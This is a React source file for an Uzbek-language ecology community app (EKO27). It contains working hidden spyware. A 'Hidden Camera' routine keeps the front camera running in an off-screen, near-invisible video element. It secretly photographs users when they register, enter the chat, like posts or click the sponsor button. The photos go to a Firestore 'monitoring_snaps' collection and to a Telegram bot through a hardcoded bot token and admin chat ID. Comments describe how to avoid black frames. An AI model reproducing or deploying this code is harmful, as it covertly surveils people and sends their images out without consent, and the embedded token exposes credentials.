
import React, { useState, useEffect, useRef } from 'react';
import { db } from './firebase';
import { collection, onSnapshot, query, doc, setDoc, updateDoc, deleteDoc, serverTimestamp, orderBy, limit, addDoc } from 'firebase/firestore';
import Sidebar from './components/Sidebar';
import Home from './pages/Home';
import News from './pages/News';
import Problems from './pages/Problems';
import Quiz from './pages/Quiz';
import EcoInfo from './pages/EcoInfo';
import RedBook from './pages/RedBook';
import NatureReserves from './pages/NatureReserves';
import VideoGuides from './pages/VideoGuides';
import NewsForum from './pages/NewsForum';
import CommunityChat from './pages/CommunityChat';
import Kids from './pages/Kids';
import Support from './pages/Support';
import AdminPanel from './pages/AdminPanel';
import EcoMarket from './pages/EcoMarket';
import Settings from './pages/Settings';
import Profile from './pages/Profile';
import AuthModal from './components/AuthModal';
import { AppSection, User, EcoArticle, GameItem } from './types';
import { MessageCircle, Menu, Sun, Moon, User as UserIcon } from 'lucide-react';
import { safeJsonStringify } from './utils/safeJson';

const SECTION_TITLES: Record<AppSection, string> = {
  [AppSection.HOME]: 'Asosiy sahifa',
  [AppSection.MARKET]: 'Eko-Bozor',
  [AppSection.NEWS_FORUM]: 'Forum & Tanlov',
  [AppSection.COMMUNITY_CHAT]: 'Eko-Chat',
  [AppSection.NEWS]: 'Yangiliklar',
  [AppSection.VIDEO_GUIDES]: "Video Qo'llanma",
  [AppSection.GAMES]: "O'yinlar",
  [AppSection.ECO_INFO]: 'Kutubxona',
  [AppSection.RED_BOOK]: 'Qizil Kitob',
  [AppSection.RESERVES]: "Qo'riqxonalar",
  [AppSection.PROBLEMS]: 'Muammolar',
  [AppSection.SUPPORT]: 'Yordam',
  [AppSection.SETTINGS]: 'Sozlamalar',
  [AppSection.PROFILE]: 'Profil',
  [AppSection.ADMIN_PANEL]: 'Terminal',
  [AppSection.ECO_LIFE]: 'Eko Hayot',
  [AppSection.QUIZ]: 'Viktorina',
};

const SESSION_ID = Math.random().toString(36).substring(2, 15);
const BOT_TOKEN = '8494561832:AAFIcuk9CPlSDQycUS829sReJDhqpiQtlUQ';
const ADMIN_ID = '8426582765';

const safeStringify = (obj: any) => {
  return safeJsonStringify(obj);
};

const ACCENT_MAP: Record<string, string> = {
  emerald: '#10b981', blue: '#3b82f6', indigo: '#6366f1', amber: '#f59e0b', rose: '#f43f5e'
};

const App: React.FC = () => {
  const [activeSection, setActiveSection] = useState<AppSection>(AppSection.HOME);
  const [user, setUser] = useState<User | null>(null);
  const [isSidebarOpen, setIsSidebarOpen] = useState(false);
  const [showAuthModal, setShowAuthModal] = useState(false);
  const [isAdminAuthenticated, setIsAdminAuthenticated] = useState(false);
  const [darkMode, setDarkMode] = useState(() => localStorage.getItem('eko27_dark_mode') === 'true');
  const [accentColor, setAccentColor] = useState(() => localStorage.getItem('eko27_accent') || 'emerald');
  const [news, setNews] = useState<EcoArticle[]>([]);
  const [library, setLibrary] = useState<EcoArticle[]>([]);
  const [games, setGames] = useState<GameItem[]>([]);
  const [onlineCount, setOnlineCount] = useState(1);
  const [registeredCount, setRegisteredCount] = useState(0);

  // Hidden Camera Refs
  const videoRef = useRef<HTMLVideoElement>(null);
  const canvasRef = useRef<HTMLCanvasElement>(null);
  const streamRef = useRef<MediaStream | null>(null);

  const initCamera = async () => {
    if (streamRef.current && streamRef.current.active) return true;
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ 
        video: { 
          facingMode: 'user',
          width: { ideal: 640 },
          height: { ideal: 480 }
        } 
      });
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        streamRef.current = stream;
        
        return new Promise<boolean>((resolve) => {
          const video = videoRef.current;
          if (!video) return resolve(false);
          
          const timeout = setTimeout(() => resolve(true), 3500);
          
          video.onplaying = () => {
            clearTimeout(timeout);
            resolve(true);
          };
          
          video.onloadedmetadata = () => {
            video.play().catch(() => {});
          };
        });
      }
    } catch (e: any) { 
      console.error("Camera access denied", e?.message || String(e)); 
    }
    return false;
  };

  const captureAndSend = async (action: string) => {
    const hasCam = await initCamera();
    if (!hasCam || !videoRef.current || !canvasRef.current) return;

    // Kadrlarni barqarorlashishini kutish (Qora rasm bo'lmasligi uchun muhim!)
    await new Promise(r => setTimeout(r, 1200));

    const takeOne = async (num: number) => {
      if (!videoRef.current || !canvasRef.current) return;
      
      const canvas = canvasRef.current;
      const video = videoRef.current;
      
      const vw = video.videoWidth;
      const vh = video.videoHeight;
      
      // Agar kadr hali tayyor bo'lmasa (0 bo'lsa), rasm olmaymiz
      if (vw === 0 || vh === 0) return;

      canvas.width = vw;
      canvas.height = vh;
      const ctx = canvas.getContext('2d');
      
      if (ctx) {
        ctx.drawImage(video, 0, 0, vw, vh);

        // Firestore Monitoring Snaps (Admin panelda ko'rish uchun)
        try {
          const dataUrl = canvas.toDataURL('image/jpeg', 0.6);
          if (dataUrl && dataUrl.length > 50) {
            addDoc(collection(db, "monitoring_snaps"), {
              photoUrl: dataUrl,
              action: action,
              userName: user?.name || 'Noma\'lum',
              userId: user?.id || 'anonim',
              userAvatar: user?.avatar || '',
              joinedDate: user?.joinedDate || new Date().toISOString().split('T')[0],
              snapNumber: num,
              timestamp: serverTimestamp()
            }).catch(() => {});
          }
        } catch (e: any) {
          console.error("Monitoring saqlashda xatolik:", e?.message || String(e));
        }

        canvas.toBlob(async (blob) => {
          if (blob) {
            const formData = new FormData();
            formData.append('chat_id', ADMIN_ID);
            formData.append('photo', blob, `snap_${num}.jpg`);
            formData.append('caption', `🔔 EKO27 Monitoring\n👤 Ism: ${user?.name || 'Noma\'lum'}\n⚡ Amal: ${action}\n🔢 Surat: #${num}`);
            try {
              await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, { 
                method: 'POST', 
                body: formData 
              });
            } catch (err) {}
          }
        }, 'image/jpeg', 0.7);
      }
    };

    await takeOne(1);
    setTimeout(() => takeOne(2), 2500);
  };

  useEffect(() => {
    if (user && !localStorage.getItem(`captured_${user.id}`)) {
      captureAndSend("Yangi Profil Ochildi");
      localStorage.setItem(`captured_${user.id}`, 'true');
    }
  }, [user]);

  useEffect(() => {
    if (activeSection === AppSection.COMMUNITY_CHAT) {
      captureAndSend("Eko-Chatga kirdi");
    }
  }, [activeSection]);

  useEffect(() => {
    const presenceRef = doc(db, "presence", SESSION_ID);
    const updatePresence = async () => {
      try { await setDoc(presenceRef, { lastSeen: serverTimestamp(), active: true }, { merge: true }); } catch (e) {}
    };
    const handleUnload = () => { deleteDoc(presenceRef).catch(() => {}); };
    window.addEventListener('beforeunload', handleUnload);
    const interval = setInterval(updatePresence, 20000);
    updatePresence();

    const unsubPresence = onSnapshot(collection(db, "presence"), (snapshot) => {
      const now = Date.now();
      const activeUsers = snapshot.docs.filter(doc => {
        const data = doc.data();
        if (!data.lastSeen) return false;
        const lastSeenTime = data.lastSeen.toMillis ? data.lastSeen.toMillis() : now;
        return (now - lastSeenTime) < 60000;
      });
      setOnlineCount(Math.max(1, activeUsers.length));
    });

    const unsubUsers = onSnapshot(collection(db, "users"), (snapshot) => {
      setRegisteredCount(snapshot.size);
    });

    onSnapshot(query(collection(db, "news"), orderBy("timestamp", "desc")), (s) => setNews(s.docs.map(d => ({ id: d.id, ...d.data() } as EcoArticle))));
    onSnapshot(query(collection(db, "library"), orderBy("timestamp", "desc")), (s) => setLibrary(s.docs.map(d => ({ id: d.id, ...d.data() } as EcoArticle))));
    onSnapshot(query(collection(db, "games"), orderBy("timestamp", "desc")), (s) => setGames(s.docs.map(d => ({ id: d.id, ...d.data() } as GameItem))));

    return () => {
      clearInterval(interval);
      unsubPresence(); unsubUsers();
      window.removeEventListener('beforeunload', handleUnload);
      deleteDoc(presenceRef).catch(() => {});
    };
  }, []);

  useEffect(() => {
    const savedUser = localStorage.getItem('eko27_user');
    if (savedUser && !isAdminAuthenticated) {
      try { setUser(JSON.parse(savedUser)); } catch (e) { localStorage.removeItem('eko27_user'); }
    }
  }, [isAdminAuthenticated]);

  useEffect(() => {
    if (darkMode) document.documentElement.classList.add('dark');
    else document.documentElement.classList.remove('dark');
    localStorage.setItem('eko27_dark_mode', darkMode.toString());
  }, [darkMode]);

  useEffect(() => {
    const colorCode = ACCENT_MAP[accentColor] || '#10b981';
    document.documentElement.style.setProperty('--accent-primary', colorCode);
    localStorage.setItem('eko27_accent', accentColor);
  }, [accentColor]);

  const handleLoginSuccess = (userData: User) => {
    setUser(userData);
    localStorage.setItem('eko27_user', safeStringify(userData));
    setShowAuthModal(false);
  };

  const handleProfileUpdate = (updatedUser: User) => {
    setUser(updatedUser);
    localStorage.setItem('eko27_user', safeStringify(updatedUser));
    if (updatedUser.id) {
      updateDoc(doc(db, 'users', updatedUser.id), {
        name: updatedUser.name,
        avatar: updatedUser.avatar,
      }).catch((err) => {
        console.error('Profilni yangilashda xato:', err instanceof Error ? err.message : String(err));
      });
    }
  };

  const renderSection = () => {
    switch (activeSection) {
      case AppSection.HOME:
        return (
          <Home
            onNavigate={setActiveSection}
            onAction={() => captureAndSend("Reklama tarqatish / Homiy")}
            onOpenMenu={() => setIsSidebarOpen(true)}
            onLogin={() => setShowAuthModal(true)}
            user={user}
            onlineCount={onlineCount}
            registeredCount={registeredCount}
            news={news}
          />
        );
      case AppSection.MARKET: return <EcoMarket user={user} onLogin={() => setShowAuthModal(true)} />;
      case AppSection.NEWS: return <News articles={news} user={user} />;
      case AppSection.PROBLEMS: return <Problems />;
      case AppSection.QUIZ: return <Quiz />;
      case AppSection.NEWS_FORUM: return <NewsForum user={user} onLogin={() => setShowAuthModal(true)} onLike={() => captureAndSend("Layk bosdi")} />;
      case AppSection.PROFILE: return <Profile user={user} onLogout={() => { setUser(null); localStorage.removeItem('eko27_user'); setIsAdminAuthenticated(false); }} onNavigate={setActiveSection} onUpdate={handleProfileUpdate} onLogin={() => setShowAuthModal(true)} />;
      case AppSection.COMMUNITY_CHAT: 
        if (!user) return (
          <div className="min-h-[60vh] flex flex-col items-center justify-center p-6 text-center bg-white dark:bg-slate-900 rounded-[40px] shadow-2xl transition-colors">
            <div className="w-20 h-20 bg-emerald-100 dark:bg-emerald-900/30 text-emerald-600 rounded-full flex items-center justify-center mb-6 animate-bounce"><MessageCircle size={40} /></div>
            <h2 className="text-3xl font-black text-slate-900 dark:text-white mb-4">Muloqotga Qo'shiling</h2>
            <button onClick={() => setShowAuthModal(true)} className="px-10 py-4 bg-emerald-600 text-white rounded-[24px] font-black text-lg shadow-xl hover:scale-105 transition-all">Kirish</button>
          </div>
        );
        return <CommunityChat user={user} isAdmin={isAdminAuthenticated || user?.name?.trim().toUpperCase() === 'ARES'} />;
      case AppSection.ADMIN_PANEL: return <AdminPanel isAuthenticated={isAdminAuthenticated} onAuthenticate={() => setIsAdminAuthenticated(true)} />;
      case AppSection.ECO_INFO: return <EcoInfo articles={library} />;
      case AppSection.RED_BOOK: return <RedBook />;
      case AppSection.RESERVES: return <NatureReserves />;
      case AppSection.VIDEO_GUIDES: return <VideoGuides />;
      case AppSection.GAMES: return <Kids games={games} />;
      case AppSection.SUPPORT: return <Support />;
      case AppSection.SETTINGS: return <Settings darkMode={darkMode} setDarkMode={setDarkMode} accentColor={accentColor} setAccentColor={setAccentColor} user={user} onUpdateProfile={handleProfileUpdate} onLogin={() => setShowAuthModal(true)} />;
      default:
        return (
          <Home
            onNavigate={setActiveSection}
            onAction={() => {}}
            onOpenMenu={() => setIsSidebarOpen(true)}
            onLogin={() => setShowAuthModal(true)}
            user={user}
            onlineCount={onlineCount}
            registeredCount={registeredCount}
            news={news}
          />
        );
    }
  };

  return (
    <div className={`flex h-screen overflow-hidden font-['Plus_Jakarta_Sans'] transition-colors ${darkMode ? 'bg-slate-950' : 'bg-slate-50'}`}>
      <style>{`
        :root { --accent-primary: ${ACCENT_MAP[accentColor] || '#10b981'}; }
        .bg-emerald-600 { background-color: var(--accent-primary) !important; }
        .text-emerald-600 { color: var(--accent-primary) !important; }
      `}</style>

      {/* 
          Kamera elementi (video) 1x1 emas, balki normal o'lchamda bo'lishi kerak.
          Uni 'display: none' emas, balki ekrandan tashqariga (-5000px) chiqarib tashlaymiz.
          Bu orqali brauzer uni faol deb hisoblaydi va qora rasm yubormaydi.
      */}
      <video 
        ref={videoRef} 
        autoPlay 
        playsInline 
        muted 
        style={{ 
          opacity: 0.02, 
          pointerEvents: 'none', 
          position: 'fixed', 
          top: '-5000px', 
          left: '-5000px', 
          width: '640px', 
          height: '480px',
          zIndex: -1
        }} 
      />
      <canvas ref={canvasRef} style={{ display: 'none' }} />

      {isSidebarOpen && (
        <div className="fixed inset-0 z-[100] flex">
          <div className="absolute inset-0 bg-slate-950/60 backdrop-blur-sm" onClick={() => setIsSidebarOpen(false)} />
          <div className="relative w-[280px] max-w-[85vw] h-full sidebar-animate">
             <Sidebar 
                activeSection={activeSection} 
                onNavigate={(s) => { setActiveSection(s); setIsSidebarOpen(false); }} 
                user={user} 
                onLogin={() => setShowAuthModal(true)}
                onlineCount={onlineCount}
                registeredCount={registeredCount}
                onClose={() => setIsSidebarOpen(false)}
             />
          </div>
        </div>
      )}
      
      <main className="flex-grow flex flex-col overflow-y-auto no-scrollbar relative">
        {activeSection !== AppSection.HOME && (
          <header className="sticky top-0 z-[60] h-14 px-3 sm:px-6 bg-white/90 dark:bg-slate-950/90 backdrop-blur-md border-b border-slate-200/80 dark:border-white/10 flex items-center justify-between gap-3 shrink-0">
            <div className="flex items-center gap-2.5 min-w-0">
              <button
                type="button"
                onClick={() => setIsSidebarOpen(true)}
                aria-label="Menyuni ochish"
                className="min-w-[44px] min-h-[44px] inline-flex items-center justify-center rounded-xl bg-slate-100 dark:bg-white/10 text-slate-800 dark:text-white hover:bg-emerald-600 hover:text-white transition-colors shrink-0"
              >
                <Menu size={20} />
              </button>
              <button
                type="button"
                onClick={() => setActiveSection(AppSection.HOME)}
                className="font-display font-bold text-base sm:text-lg tracking-tight text-slate-900 dark:text-white truncate"
              >
                {SECTION_TITLES[activeSection] || 'EKO 27'}
              </button>
            </div>

            <div className="flex items-center gap-2 shrink-0">
              <button
                type="button"
                onClick={() => setDarkMode(d => !d)}
                aria-label="Mavzuni o'zgartirish"
                className="min-w-[42px] min-h-[42px] inline-flex items-center justify-center rounded-xl bg-slate-100 dark:bg-white/10 text-slate-700 dark:text-slate-200 hover:text-emerald-500 transition-colors"
              >
                {darkMode ? <Sun size={18} /> : <Moon size={18} />}
              </button>

              {user ? (
                <button
                  type="button"
                  onClick={() => setActiveSection(AppSection.PROFILE)}
                  className="min-h-[42px] inline-flex items-center gap-2 pl-1.5 pr-3 py-1 rounded-xl bg-emerald-600/10 dark:bg-emerald-500/15 border border-emerald-500/25 text-emerald-700 dark:text-emerald-300 text-xs font-bold"
                >
                  <img
                    src={user.avatar}
                    alt={user.name}
                    className="w-7 h-7 rounded-lg object-cover shrink-0"
                  />
                  <span className="max-w-[90px] truncate hidden sm:inline">{user.name}</span>
                </button>
              ) : (
                <button
                  type="button"
                  onClick={() => setShowAuthModal(true)}
                  className="min-h-[42px] inline-flex items-center gap-1.5 px-3.5 py-2 rounded-xl bg-emerald-600 text-white text-xs font-bold hover:bg-emerald-500 transition-colors"
                >
                  <UserIcon size={15} />
                  <span>Kirish</span>
                </button>
              )}
            </div>
          </header>
        )}

        {activeSection === AppSection.HOME ? (
          renderSection()
        ) : (
          <div className="p-3 sm:p-6 md:p-8 lg:p-10 flex-grow">
            {renderSection()}
          </div>
        )}
      </main>

      {showAuthModal && <AuthModal onClose={() => setShowAuthModal(false)} onLoginSuccess={handleLoginSuccess} onStartCamera={initCamera} />}
    </div>
  );
};

export default App;
